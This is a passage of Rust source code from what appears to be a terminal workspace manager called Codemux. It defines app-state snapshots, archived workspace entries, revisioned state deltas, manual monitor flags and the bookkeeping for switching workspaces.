/// metadata is kept here to restore it later — or to delete its
/// worktree explicitly from the archive UI. Lives in
/// [`AppStateSnapshot::archived_workspaces`], so it persists to
/// layout.json and reaches the frontend through the ordinary snapshot
/// emit with zero extra plumbing.
///
/// Every optional field is `#[serde(default)]` so entries written by a
/// future version with more fields still load on this one, matching the
/// additive-field convention used across the snapshot types.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ArchivedWorkspaceSnapshot {
    /// Identity of the archive entry itself (fresh UUID at archive
    /// time). The original workspace id is NOT reused because a
    /// restore creates a brand-new workspace — keeping the ids apart
    /// prevents stale frontend references from resolving to the entry.
    pub archive_id: String,
    /// The id the workspace had when it was archived. Informational
    /// only (e.g. for correlating logs); never looked up against live
    /// state.
    pub workspace_id: String,
    pub title: String,
    pub cwd: String,
    #[serde(default)]
    pub worktree_path: Option<String>,
    #[serde(default)]
    pub project_root: Option<String>,
    #[serde(default)]
    pub project_uid: Option<String>,
    #[serde(default)]
    pub workspace_kind: Option<String>,
    #[serde(default)]
    pub git_branch: Option<String>,
    #[serde(default)]
    pub protected: bool,
    /// Optimistic default mirrors `WorkspaceSnapshot::is_git` — see the
    /// rationale on that field.
    #[serde(default = "default_true")]
    pub is_git: bool,
    /// Preserve the workspace's pin across non-destructive archive/restore.
    #[serde(default)]
    pub pinned_at: Option<i64>,
    /// `WorkspaceSnapshot::parent_workspace_id`, restored with the workspace.
    #[serde(default)]
    pub parent_workspace_id: Option<String>,
    /// Unix seconds at archive time. Lets the frontend sort the archive
    /// list by recency without a separate timestamp store.
    pub archived_at: u64,
}

/// Fields of a workspace created for an agent-started chat.
struct ChatChildWorkspace {
    parent_workspace_id: Option<String>,
    title: String,
    cwd: String,
    project_root: Option<String>,
    project_uid: Option<String>,
    is_git: bool,
    git_branch: Option<String>,
    host_id: Option<i64>,
    remote_cwd: Option<String>,
    remote_root: Option<String>,
    attach_only: bool,
    imported_snapshot_only: Option<bool>,
}

/// Checkouts whose files are being removed, one entry per fence.
static REMOVING_CHECKOUTS: Mutex<Vec<PathBuf>> = Mutex::new(Vec::new());

fn checkout_being_removed(path: &Path) -> bool {
    REMOVING_CHECKOUTS
        .lock()
        .unwrap()
        .iter()
        .any(|root| crate::workspace_paths::path_within(path, root))
}

/// See [`AppStateStore::fence_checkout_removal`].
pub struct CheckoutRemovalFence(PathBuf);

impl Drop for CheckoutRemovalFence {
    fn drop(&mut self) {
        let mut removing = REMOVING_CHECKOUTS.lock().unwrap();
        if let Some(index) = removing.iter().position(|root| root == &self.0) {
            removing.remove(index);
        }
    }
}

/// An archive entry for a chat child workspace: no worktree of its own, and
/// a parent. Several can share one folder, so the folder is not its identity.
pub fn is_chat_child_entry(entry: &ArchivedWorkspaceSnapshot) -> bool {
    entry.worktree_path.is_none() && entry.parent_workspace_id.is_some()
}

/// Copy the archive-relevant fields out of a live workspace. Pure —
/// callers decide when to add the result to state (specifically AFTER
/// the close path succeeded, so a failed teardown never leaves a
/// phantom archive entry).
pub fn build_archive_entry(ws: &WorkspaceSnapshot) -> ArchivedWorkspaceSnapshot {
    ArchivedWorkspaceSnapshot {
        archive_id: uuid::Uuid::now_v7().to_string(),
        workspace_id: ws.workspace_id.0.clone(),
        title: ws.title.clone(),
        cwd: ws.cwd.clone(),
        worktree_path: ws.worktree_path.clone(),
        project_root: ws.project_root.clone(),
        project_uid: ws.project_uid.clone(),
        workspace_kind: ws.workspace_kind.clone(),
        git_branch: ws.git_branch.clone(),
        protected: ws.protected,
        is_git: ws.is_git,
        pinned_at: ws.pinned_at,
        parent_workspace_id: ws.parent_workspace_id.clone(),
        archived_at: std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0),
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PersistenceSchema {
    pub schema_version: u32,
    pub stores_layout_metadata: bool,
    pub stores_terminal_metadata: bool,
    pub stores_live_process_state: bool,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CodemuxConfigSnapshot {
    pub config_version: u32,
    pub default_shell: Option<String>,
    pub theme_source: String,
    pub linux_first: bool,
    /// Unused. The synced `notifications.sound_enabled` setting decides;
    /// kept because older peers still require it in synced snapshots.
    pub notification_sound_enabled: bool,
    #[serde(default = "default_true")]
    pub ai_commit_message_enabled: bool,
    #[serde(default)]
    pub ai_commit_message_cli: Option<String>,
    #[serde(default)]
    pub ai_commit_message_model: Option<String>,
    #[serde(default)]
    pub ai_resolver_enabled: bool,
    #[serde(default)]
    pub ai_resolver_cli: Option<String>,
    #[serde(default)]
    pub ai_resolver_model: Option<String>,
    #[serde(default = "default_resolver_strategy")]
    pub ai_resolver_strategy: String,
}

fn default_true() -> bool {
    true
}

fn default_resolver_strategy() -> String {
    "smart_merge".to_string()
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct PortInfoSnapshot {
    pub port: u16,
    pub pid: u32,
    pub process_name: String,
    pub workspace_id: Option<String>,
    pub label: Option<String>,
    /// Discovery source: `None` = OS-level scan, `Some("docker")` = a
    /// published container port. Drives the dedicated "Docker" group in the
    /// ports UI. `#[serde(default)]` keeps older persisted snapshots loadable.
    #[serde(default)]
    pub source: Option<String>,
}

/// The git-metadata subset of [`WorkspaceSnapshot`] carried by
/// [`AppStateDelta::WorkspaceGit`]. Exactly the fields
/// [`AppStateStore::update_workspace_git_info`] writes — nothing else from the
/// workspace travels on this domain, so a delta can never move selection,
/// focus or PR state.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct WorkspaceGitDelta {
    pub is_git: bool,
    pub git_branch: Option<String>,
    pub git_ahead: u32,
    pub git_behind: u32,
    pub git_additions: u32,
    pub git_deletions: u32,
    pub git_changed_files: u32,
}

/// One domain-scoped change to the app state, small enough that a steady-state
/// metadata refresh no longer ships (and re-parses) the whole world.
///
/// Deltas ride the SAME revision counter as [`AppStateSnapshot`], so the
/// renderer sees one totally ordered stream: a delta at revision N reflects the
/// state at N, and a snapshot at N supersedes every delta at or below N.
/// Deliberately narrow — no *background* variant carries `active_workspace_id`,
/// so a background delta can never clobber the optimistic selection. The one
/// variant that does move it, [`Self::ActiveWorkspace`], is only ever produced
/// by a user-initiated activation, and it is the confirmation the optimistic
/// selection is waiting for.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(tag = "domain", rename_all = "snake_case")]
pub enum AppStateDelta {
    WorkspaceGit {
        workspace_id: String,
        git: WorkspaceGitDelta,
    },
    DetectedPorts {
        ports: Vec<PortInfoSnapshot>,
    },
    PaneStatus {
        pane_id: String,
        /// `None` clears the pane's entry (the map only stores non-idle panes).
        status: Option<PaneStatus>,
    },
    /// A workspace switch. Carries exactly what
    /// [`AppStateStore::record_workspace_switch`] mutates, so applying it
    /// yields the same snapshot the full emit used to ship — minus the
    /// ~600KB of workspaces the switch never touched. The wire shape is
    /// mirrored by `ActiveWorkspaceDelta` in `src/tauri/types.ts` and consumed
    /// by `applyActiveWorkspaceDelta` in `src/stores/app-store.ts`.
    ActiveWorkspace {
        /// The new `active_workspace_id`.
        workspace_id: String,
        /// The `active_workspace_id` before the switch; `None` when nothing
        /// was active. Equal to `workspace_id` on a re-activation.
        previous_workspace_id: Option<String>,
        /// The incoming workspace's fresh `last_visited_at` stamp. Its
        /// `notification_count` is also cleared and its notifications
        /// marked read — implied by the domain, not carried.
        last_visited_at: i64,
        /// The outgoing workspace's `last_visited_at` stamp, when there was
        /// one and it still exists (leaving counts as having seen it).
        previous_last_visited_at: Option<i64>,
        /// Panes whose `Review` status the switch removed from
        /// `pane_statuses` (the incoming workspace's active surface).
        cleared_review_pane_ids: Vec<String>,
    },
}

/// A delta plus the revision it reflects — the `app-state-delta` payload.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct RevisionedDelta {
    pub revision: u64,
    /// The backend process that stamped `revision` — see [`instance_token`].
    /// `#[serde(default)]` for older peers, where an empty token reads as
    /// "unstamped" and leaves the renderer's baseline alone.
    #[serde(default)]
    pub instance: String,
    pub delta: AppStateDelta,
}

/// Event carrying a single [`RevisionedDelta`].
pub const APP_STATE_DELTA_EVENT: &str = "app-state-delta";

/// Event carrying only the current revision counter — the resync safety net.
pub const APP_STATE_REVISION_EVENT: &str = "app-state-revision";

/// Payload of [`APP_STATE_REVISION_EVENT`].
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct RevisionHeartbeat {
    pub revision: u64,
    /// The backend process that owns `revision` — see [`instance_token`].
    #[serde(default)]
    pub instance: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AppStateSnapshot {
    pub schema_version: u32,
    /// Monotonic, app-lifetime emit counter stamped by [`emit_app_state`].
    /// Strictly increasing per emitted snapshot so the renderer can drop a
    /// snapshot that lost the race to a newer one (out-of-order background
    /// emits must never overwrite interaction state). Not a persistence
    /// marker — that is `schema_version`. `#[serde(default)]` keeps snapshots
    /// persisted before this field loadable, and 0 reads as "unrevisioned".
    #[serde(default)]
    pub snapshot_revision: u64,
    /// The backend process that stamped `snapshot_revision` — see
    /// [`instance_token`]. `snapshot_revision` restarts at 0 on every launch,
    /// so a revision number is only comparable against another from the SAME
    /// instance; this field is what makes that comparison well-defined for a
    /// web-remote client that outlives the backend. Zeroed alongside the
    /// revision in [`AppStateStore::persistable_snapshot`], and empty on an
    /// older backend, which both read as "unstamped".
    #[serde(default)]
    pub snapshot_instance: String,
    pub active_workspace_id: WorkspaceId,
    pub workspaces: Vec<WorkspaceSnapshot>,
    pub terminal_sessions: Vec<TerminalSessionSnapshot>,
    pub browser_sessions: Vec<BrowserSessionSnapshot>,
    #[serde(default)]
    pub agent_browser_sessions: Vec<AgentBrowserSession>,
    pub notifications: Vec<NotificationSnapshot>,
    #[serde(default)]
    pub detected_ports: Vec<PortInfoSnapshot>,
    /// Per-pane agent status (pane_id → status). Only non-idle entries are stored.
    ///
    /// Read through [`AppStateStore::snapshot`] and friends this map is
    /// already *effective*: the runtime-only [`Self::manual_monitors`] flags
    /// have been folded in (see [`apply_manual_monitors`]). Under the store's
    /// own lock it is the raw provider-published status, which is what lets
    /// `monitor stop` restore whatever the pane was really doing.
    #[serde(default)]
    pub pane_statuses: HashMap<String, PaneStatus>,
    /// Panes an agent explicitly declared as monitoring, keyed by pane id with
    /// an optional human reason ("watching CI on #482").
    ///
    /// The provider-agnostic half of the Monitoring status: any agent — a
    /// terminal one, a chat one, one Codemux has no event stream for at all —
    /// can run `codemux monitor start` and get the calm badge. Purely runtime
    /// state: it is emitted to the frontend (the chat bar needs the reason)
    /// but [`persistable_snapshot`] clears it before `layout.json` is written,
    /// because a flag set by a process that died at quit describes nothing.
    #[serde(default)]
    pub manual_monitors: HashMap<String, Option<String>>,
    /// Workspaces the user archived (closed but restorable — see
    /// [`ArchivedWorkspaceSnapshot`]). Additive: old layout.json files
    /// deserialize as an empty list, and persisting/emitting comes for
    /// free because the whole snapshot is written/emitted wholesale.
    #[serde(default)]
    pub archived_workspaces: Vec<ArchivedWorkspaceSnapshot>,
    pub persistence: PersistenceSchema,
    pub config: CodemuxConfigSnapshot,
}

/// Initial chat binding published atomically with its workspace.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct InitialChatPane {
    pub provider: crate::agent_provider::ProviderKind,
    pub thread_id: String,
}

/// Where an attach-in-place workspace lives and how it is labelled. See
/// [`AppStateStore::create_remote_attach_workspace`].
#[derive(Debug, Clone)]
pub struct RemoteAttachWorkspace {
    pub title: String,
    pub host_id: i64,
    /// The workspace's directory on the host.
    pub remote_cwd: String,
    /// False for a host's home directory, which is not a checkout.
    pub is_git: bool,
    pub git_branch: Option<String>,
    pub project_root: Option<String>,
    /// The project's checkout on the host, which env names as the root
    /// there. A device thread's `project_root` is this computer's path, so
    /// this is what keeps env on the device. `None` means `remote_cwd`.
    pub remote_root: Option<String>,
    pub project_uid: Option<String>,
    pub workspace_kind: Option<String>,
}

pub struct AppStateStore {
    inner: Mutex<AppStateSnapshot>,
    terminal_close_scope: Mutex<Option<(WorkspaceId, Option<SurfaceId>)>>,
    // Runtime-only lookup authority, bounded by live workspace ids. Always
    // acquire `inner` first; validation and PR publication share that lock.
    pr_lookup_authorities: Mutex<HashMap<String, Arc<()>>>,
}

pub(crate) struct TerminalCloseScope<'a>(&'a Mutex<Option<(WorkspaceId, Option<SurfaceId>)>>);

impl Drop for TerminalCloseScope<'_> {
    fn drop(&mut self) {
        self.0.lock().unwrap().take();
    }
}

/// Authority captured before a workspace PR lookup starts. Arc identity is a
/// generation without counter wraparound or any serialized snapshot fields.
#[derive(Clone)]
pub(crate) struct WorkspacePrLookup {
    pub(crate) workspace_id: String,
    pub(crate) cwd: String,
    authority: Arc<()>,
    explicit: bool,
}

/// Operation-local stored path identities, retained across mutation I/O even
/// if the initiating workspace closes. Never serialized or globally registered.
pub(crate) struct WorkspacePrMutationScope {
    paths: Vec<String>,
}

impl WorkspacePrMutationScope {
    fn matches(&self, workspace: &WorkspaceSnapshot) -> bool {
        !workspace.attach_only
            && self.paths.iter().any(|path| {
                let path = Path::new(path);
                Path::new(&workspace.cwd) == path
                    || workspace
                        .worktree_path
                        .as_deref()
                        .is_some_and(|p| Path::new(p) == path)
                    || workspace
                        .project_root
                        .as_deref()
                        .is_some_and(|p| Path::new(p) == path)
            })
    }
}

fn write_workspace_prs(workspace: &mut WorkspaceSnapshot, prs: Vec<WorkspacePr>) -> bool {
    let primary = prs.first();
    let pr_number = primary.map(|pr| pr.number);
    let pr_state = primary.map(|pr| pr.state.clone());
    let pr_url = primary.map(|pr| pr.url.clone());
    let pr_head_branch = primary.and_then(|pr| pr.head_branch.clone());
    if workspace.prs == prs
        && workspace.pr_number == pr_number
        && workspace.pr_state == pr_state
        && workspace.pr_url == pr_url
        && workspace.pr_head_branch == pr_head_branch
    {
        return false;
    }
    workspace.prs = prs;
    workspace.pr_number = pr_number;
    workspace.pr_state = pr_state;
    workspace.pr_url = pr_url;
    workspace.pr_head_branch = pr_head_branch;
    true
}

/// Outcome of an atomic lookup-and-insert
/// ([`AppStateStore::adopt_or_create_worktree_workspace`],
/// [`AppStateStore::open_or_create_workspace`]): either an existing live
/// workspace already claimed the path (adopt it — do NOT run the
/// create-side effects again), or a fresh workspace was inserted (for a
/// worktree, with its `worktree_path` claim already stamped).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WorktreeWorkspaceClaim {
    /// Id of the live workspace that already claims the path.
    Adopted(String),
    /// Id of the freshly created workspace.
    Created(WorkspaceId),
}

/// Write the git subset onto a workspace, returning whether anything moved.
/// Shared by the plain writer and the delta writer so both agree on exactly
/// which fields the `WorkspaceGit` domain owns.
fn write_workspace_git(
    snapshot: &mut AppStateSnapshot,
    workspace_id: &str,
    git: WorkspaceGitDelta,
) -> bool {
    let Some(workspace) = snapshot
        .workspaces
        .iter_mut()
        .find(|workspace| workspace.workspace_id.0 == workspace_id)
    else {
        return false;
    };
    let changed = workspace.is_git != git.is_git
        || workspace.git_branch != git.git_branch
        || workspace.git_ahead != git.git_ahead
        || workspace.git_behind != git.git_behind
        || workspace.git_additions != git.git_additions
        || workspace.git_deletions != git.git_deletions
        || workspace.git_changed_files != git.git_changed_files;
    if !changed {
        return false;
    }
    workspace.is_git = git.is_git;
    workspace.git_branch = git.git_branch;
    workspace.git_ahead = git.git_ahead;
    workspace.git_behind = git.git_behind;
    workspace.git_additions = git.git_additions;
    workspace.git_deletions = git.git_deletions;
    workspace.git_changed_files = git.git_changed_files;
    true
}

/// Drop a session's pane from `pane_statuses` when it is mid-run
/// (working/permission). Returns the pane id that was cleared, or `None` when
/// the session has no pane or the pane was not in a transient state.
fn clear_transient_pane_status(
    snapshot: &mut AppStateSnapshot,
    session_id: &str,
) -> Option<String> {
    let pane_id = snapshot.workspaces.iter().find_map(|ws| {
        ws.surfaces
            .iter()
            .find_map(|s| find_terminal_pane_id(&s.root, session_id))
    })?;
    match snapshot.pane_statuses.get(&pane_id.0) {
        Some(PaneStatus::Working | PaneStatus::Permission) => {
            snapshot.pane_statuses.remove(&pane_id.0);
            Some(pane_id.0)
        }
        _ => None,
    }
}

fn terminal_count_for_workspace(workspace: &WorkspaceSnapshot) -> usize {
    collect_terminal_sessions(&workspace.surfaces).len()
}

/// Title for a new terminal tab: the lowest "Terminal N" no tab in the
/// workspace already uses. Counting terminal-kind tabs instead misnumbers,
/// because Agent Chat tabs share `TabKind::Terminal` and closing a middle tab
/// would hand out a number that is still taken. A workspace's default tab is
/// a bare "Terminal", which reads as number 1.
fn next_terminal_tab_title(tabs: &[TabSnapshot]) -> String {
    let used: std::collections::HashSet<usize> = tabs
        .iter()
        .filter_map(|tab| match tab.title.as_str() {
            "Terminal" => Some(1),
            title => title.strip_prefix("Terminal ")?.parse().ok(),
        })
        .collect();
    let n = (1..).find(|n| !used.contains(n)).unwrap_or(1);
    format!("Terminal {n}")
}

/// Drop every manual-monitor flag whose pane no longer exists.
///
/// A flag is a claim by a live process about a specific pane, so the pane
/// going away ends it. Closing a *pane* clears its own flag explicitly
/// ([`AppStateStore::clear_manual_monitors_for_panes`], called from
/// `close_pane_impl`), but closing or archiving a whole workspace removes
/// every pane in it in one move without ever naming them — so this runs on
/// the way out of [`AppStateStore::close_workspace`] and sweeps the lot.
///
/// A whole-map prune rather than a walk of the removed workspace's surfaces:
/// it is the same handful of comparisons (the map is empty in the
/// overwhelming majority of sessions, and holds single digits otherwise),
/// and it cannot be defeated by some future removal path that forgets to
/// call it with the right pane ids.
fn prune_manual_monitors(snapshot: &mut AppStateSnapshot) {
    if snapshot.manual_monitors.is_empty() {
        return;
    }
    let workspaces = std::mem::take(&mut snapshot.workspaces);
    snapshot
        .manual_monitors
        .retain(|pane_id, _| find_workspace_id_for_pane(&workspaces, pane_id).is_some());
    snapshot.workspaces = workspaces;
}

impl Default for AppStateStore {
    fn default() -> Self {
        Self {
            inner: Mutex::new(default_app_state()),
            pr_lookup_authorities: Mutex::new(HashMap::new()),
            terminal_close_scope: Mutex::new(None),
        }
    }
}

/// Fold the runtime-only manual-monitor flags into `pane_statuses`.
///
/// **The one place** the two halves of the Monitoring status meet. The
/// automatic (Claude subagent tracker) half writes `PaneStatus::Monitoring`
/// straight into `pane_statuses` and never touches this; the provider-agnostic
/// half (`codemux monitor start`) only sets a flag, and this is what turns
/// that flag into a status every reader already understands.
///
/// Combining on the way *out* rather than at write time is deliberate: the
/// stored status stays the raw thing the provider published, so
/// `codemux monitor stop` reveals whatever the pane was really doing
/// underneath instead of having to remember it separately.
///
/// The ladder: `Working`/`Permission` beat the flag outright — an agent that
/// is mid-run or blocked on the user is not "quietly watching", and a badge
/// that hides a permission prompt is a bug with a UI. Absent / `Idle` /
/// `Review` / `Monitoring` all report `Monitoring`.
/// A flag whose pane has since closed is ignored (and dropped from the clone)
/// rather than trusted: pane ids are the only thing tying a flag to anything
/// real, and a badge on a pane that no longer exists cannot be turned off from
/// the UI. That is a read-side guard on the *snapshot*, not a fix for the
/// stored map — see [`prune_manual_monitors`], which is what keeps the real
/// one bounded.
fn apply_manual_monitors(snapshot: &mut AppStateSnapshot) {
    if snapshot.manual_monitors.is_empty() {
        return;
    }
    let flagged: Vec<String> = snapshot.manual_monitors.keys().cloned().collect();
    for pane_id in flagged {
        if find_workspace_id_for_pane(&snapshot.workspaces, &pane_id).is_none() {
            snapshot.manual_monitors.remove(&pane_id);
            continue;
        }
        match snapshot.pane_statuses.get(&pane_id) {
            Some(PaneStatus::Working | PaneStatus::Permission) => {}
            _ => {
                snapshot
                    .pane_statuses
                    .insert(pane_id, PaneStatus::Monitoring);
            }
        }
    }
}

fn build_pty_hydration_plan(
    snapshot: &AppStateSnapshot,
    workspace: &WorkspaceSnapshot,
) -> PtyHydrationPlan {
    let workspace_input = PtyHydrationWorkspace {
        workspace_id: workspace.workspace_id.0.clone(),
        title: workspace.title.clone(),
        cwd: workspace.cwd.clone(),
        git_branch: workspace.git_branch.clone(),
        worktree_path: workspace.worktree_path.clone(),
        project_root: workspace.project_root.clone(),
        project_uid: workspace.project_uid.clone(),
        host_id: workspace.host_id,
        remote_cwd: workspace.remote_cwd.clone(),
        remote_root: workspace.remote_root.clone(),
        attach_only: workspace.attach_only,
    };
    let sessions = collect_terminal_sessions(&workspace.surfaces)
        .into_iter()
        .map(|session_id| {
            let persisted = snapshot
                .terminal_sessions
                .iter()
                .find(|session| session.session_id.0 == session_id);
            let pane_id = workspace.surfaces.iter().find_map(|surface| {
                find_terminal_pane_id(&surface.root, &session_id).map(|pane_id| pane_id.0)
            });
            PtyHydrationSession {
                session_id,
                daemon_unused: persisted.is_some_and(|session| session.daemon_unused),
                restore_predecessor_session_id: persisted
                    .and_then(|session| session.restore_predecessor_session_id.clone()),
                pane_id,
                cwd: persisted
                    .map(|session| session.cwd.clone())
                    .filter(|cwd| !cwd.is_empty())
                    .unwrap_or_else(|| workspace.cwd.clone()),
                original_command: persisted.and_then(|session| session.original_command.clone()),
                adapter_captures: persisted
                    .map(|session| session.adapter_captures.clone())
                    .unwrap_or_default(),
            }
        })
        .collect();
    PtyHydrationPlan {
        workspace: workspace_input,
        sessions,
    }
}

impl AppStateStore {
    /// Synchronous canonical admission; state -> database -> delegation journal.
    /// Never call a state getter/mutator recursively or await in this callback.
    pub(crate) fn with_canonical_snapshot<T>(&self, f: impl FnOnce(&AppStateSnapshot) -> T) -> T {
        f(&self.inner.lock().unwrap())
    }
    pub fn snapshot(&self) -> AppStateSnapshot {
        let mut snapshot = self.inner.lock().unwrap().clone();
        apply_manual_monitors(&mut snapshot);
        snapshot
    }

    /// Clone the state and stamp it with the next revision **without releasing
    /// the lock in between**, so snapshots and deltas form one totally ordered
    /// stream. Every emitted snapshot goes through here — including the ones
    /// the [`EmitDebouncer`] flushes.
    pub fn stamped_snapshot(&self) -> AppStateSnapshot {
        let guard = self.inner.lock().unwrap();
        let mut snapshot = guard.clone();
        apply_manual_monitors(&mut snapshot);
        snapshot.snapshot_revision = next_revision();
        snapshot.snapshot_instance = instance_token().to_string();
        snapshot
    }

    /// Clone the state and label it with the revision it *already* reflects,
    /// consuming nothing. For reads (`get_app_state`, and through it the
    /// renderer's resync): a fetch is not a mutation, and consuming a revision
    /// here would punch a hole in the delta sequence the renderer checks for
    /// contiguity. The clone can only be newer than the label it carries —
    /// never older — which is exactly what a resync baseline needs.
    pub fn snapshot_at_current_revision(&self) -> AppStateSnapshot {
        let guard = self.inner.lock().unwrap();
        let mut snapshot = guard.clone();
        apply_manual_monitors(&mut snapshot);
        snapshot.snapshot_revision = current_revision();
        snapshot.snapshot_instance = instance_token().to_string();
        snapshot
    }

    /// Run `mutate` under the state lock and, when it reports a change worth
    /// shipping, stamp the next revision before the lock is released. That
    /// pairing is the whole ordering guarantee: a delta at revision N reflects
    /// the state at N, so a later snapshot at M > N supersedes it.
    fn mutate_with_delta(
        &self,
        mutate: impl FnOnce(&mut AppStateSnapshot) -> Option<AppStateDelta>,
    ) -> Option<RevisionedDelta> {
        let mut guard = self.inner.lock().unwrap();
        let delta = mutate(&mut guard)?;
        Some(RevisionedDelta {
            revision: next_revision(),
            instance: instance_token().to_string(),
            delta,
        })
    }

    pub fn replace_snapshot(&self, mut snapshot: AppStateSnapshot) {
        // Seal legacy provenance at restore, before mutable host/pane metadata
        // can change. Ordinary and remote shells stay independently live.
        for workspace in &mut snapshot.workspaces {
            if workspace.imported_snapshot_only.is_none() {
                workspace.imported_snapshot_only = Some(workspace.is_local_import_snapshot_only());
            }
        }
        let mut current = self.inner.lock().unwrap();
        self.pr_lookup_authorities.lock().unwrap().clear();
        for terminal in &mut snapshot.terminal_sessions {
            terminal.daemon_unused = false;
        }
        *current = snapshot;
    }

    /// Remove all workspaces and sessions, keeping config intact.
    /// Used on first launch so the splash screen shows instead of
    /// the auto-created CWD workspace from default_app_state().
    pub fn clear_workspaces(&self) {
        let mut snapshot = self.inner.lock().unwrap();
        snapshot.workspaces.clear();
        self.pr_lookup_authorities.lock().unwrap().clear();
        snapshot.terminal_sessions.clear();
        snapshot.active_workspace_id = WorkspaceId(String::new());
    }

    pub fn set_ai_commit_message_enabled(&self, enabled: bool) {
        self.inner.lock().unwrap().config.ai_commit_message_enabled = enabled;
    }

    pub fn set_ai_commit_message_cli(&self, cli: Option<String>) {
        self.inner.lock().unwrap().config.ai_commit_message_cli = cli;
    }

    pub fn set_ai_commit_message_model(&self, model: Option<String>) {
        self.inner.lock().unwrap().config.ai_commit_message_model = model;
    }

    pub fn set_ai_resolver_enabled(&self, enabled: bool) {
        self.inner.lock().unwrap().config.ai_resolver_enabled = enabled;
    }

    pub fn set_ai_resolver_cli(&self, cli: Option<String>) {
        self.inner.lock().unwrap().config.ai_resolver_cli = cli;
    }

    pub fn set_ai_resolver_model(&self, model: Option<String>) {
        self.inner.lock().unwrap().config.ai_resolver_model = model;
    }

    pub fn set_ai_resolver_strategy(&self, strategy: String) {
        self.inner.lock().unwrap().config.ai_resolver_strategy = strategy;
    }

    pub fn active_terminal_session_id(&self) -> Option<SessionId> {
        let snapshot = self.inner.lock().unwrap();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id == snapshot.active_workspace_id)?;
        let surface = workspace
            .surfaces
            .iter()
            .find(|surface| surface.surface_id == workspace.active_surface_id)?;
        session_id_for_pane(&surface.root, &surface.active_pane_id)
    }

    /// The bookkeeping every workspace switch owes, whatever surface the
    /// switch came in through — sidebar click, palette, keyboard jump,
    /// control socket, or a pane/session activation that happens to live
    /// in another workspace. Centralised so no activation path can move
    /// `active_workspace_id` while forgetting the ledger around it:
    ///
    /// - Leaving a workspace counts as having visited it up to this
    ///   moment. Without this, work the user sat and watched finish turns
    ///   bold-unread the instant they switch away: the pane writers stamp
    ///   `last_active_at` even while the workspace is focused, and only
    ///   the incoming side used to move `last_visited_at`, so
    ///   `last_active_at > last_visited_at` came out true for the one
    ///   workspace the user had definitely seen.
    /// - The incoming workspace's notifications are marked read, its
    ///   badge count cleared, its active surface's Review statuses
    ///   dropped, and its own visit stamped.
    ///
    /// Callers must have verified that `workspace_id` names an existing
    /// workspace.
    ///
    /// Returns the [`AppStateDelta::ActiveWorkspace`] describing exactly the
    /// writes made, so the activate path can ship it instead of a full
    /// snapshot. Every field written here must be carried by (or implied
    /// by) that delta — see its doc — or the renderer's copy diverges until
    /// the next full snapshot.
    fn record_workspace_switch(snapshot: &mut AppStateSnapshot, workspace_id: &str) -> AppStateDelta {
        let previous_id = snapshot.active_workspace_id.0.clone();
        let mut previous_last_visited_at = None;
        if previous_id != workspace_id {
            if let Some(previous) = snapshot
                .workspaces
                .iter_mut()
                .find(|workspace| workspace.workspace_id.0 == previous_id)
            {
                let stamp = current_time_ms_signed();
                previous.last_visited_at = Some(stamp);
                previous_last_visited_at = Some(stamp);
            }
        }
        snapshot.active_workspace_id = WorkspaceId(workspace_id.to_string());
        for notification in snapshot.notifications.iter_mut() {
            if notification.workspace_id.0 == workspace_id {
                notification.read = true;
            }
        }
        // Clear review statuses only for the active tab's panes (not all tabs)
        let mut cleared_review_pane_ids = Vec::new();
        if let Some(workspace) = snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        {
            let active_surface_id = workspace.active_surface_id.clone();
            if let Some(surface) = workspace
                .surfaces
                .iter()
                .find(|s| s.surface_id == active_surface_id)
            {
                let pane_ids = collect_pane_ids_from_node(&surface.root);
                for pid in pane_ids {
                    if snapshot.pane_statuses.get(&pid) == Some(&PaneStatus::Review) {
                        snapshot.pane_statuses.remove(&pid);
                        cleared_review_pane_ids.push(pid);
                    }
                }
            }
        }
        let last_visited_at = current_time_ms_signed();
        if let Some(workspace) = snapshot
            .workspaces
            .iter_mut()
            .find(|workspace| workspace.workspace_id.0 == workspace_id)
        {
            workspace.notification_count = 0;
            workspace.last_visited_at = Some(last_visited_at);
        }
        AppStateDelta::ActiveWorkspace {
            workspace_id: workspace_id.to_string(),
            previous_workspace_id: (!previous_id.is_empty()).then_some(previous_id),
            last_visited_at,
            previous_last_visited_at,
            cleared_review_pane_ids,
        }
    }

    pub fn activate_terminal_session(&self, session_id: &str) -> bool {
        self.activate_terminal_session_with_selection(session_id, true)
    }

    pub fn activate_terminal_session_with_selection(&self, session_id: &str, select: bool) -> bool {
        let mut snapshot = self.inner.lock().unwrap();
        Self::with_workspace_selection(&mut snapshot, select, |snapshot| {
            // Locate first, mutate after: the switch bookkeeping needs the
            // whole snapshot, so the target has to be named by index rather
            // than held as a borrow into the workspace list.
            let mut target: Option<(usize, usize, PaneId)> = None;
            'search: for (workspace_index, workspace) in snapshot.workspaces.iter().enumerate() {
                for (surface_index, surface) in workspace.surfaces.iter().enumerate() {
                    if let Some(pane_id) = find_terminal_pane_id(&surface.root, session_id) {
                        target = Some((workspace_index, surface_index, pane_id));
                        break 'search;
                    }
                }
            }
            let Some((workspace_index, surface_index, pane_id)) = target else {
                return false;
            };

            let workspace = &mut snapshot.workspaces[workspace_index];
            let workspace_id = workspace.workspace_id.clone();
            workspace.active_surface_id = workspace.surfaces[surface_index].surface_id.clone();
            workspace.surfaces[surface_index].active_pane_id = pane_id;
            // A session can be focused from another workspace (jump-to-session
            // navigation): that is a workspace switch and owes the same visit
            // bookkeeping as an explicit activation. Within the already-active
            // workspace it is only a focus move — re-stamping would clear
            // Review badges the user hasn't looked at.
            if select && snapshot.active_workspace_id != workspace_id {
                Self::record_workspace_switch(snapshot, &workspace_id.0);
            }
            true
        })
    }

    /// Keep remote workspace mutations atomic with respect to selection too:
    /// no snapshot or desktop activation can interleave with the mutation and
    /// its selection preservation. Removing the desktop's workspace is the
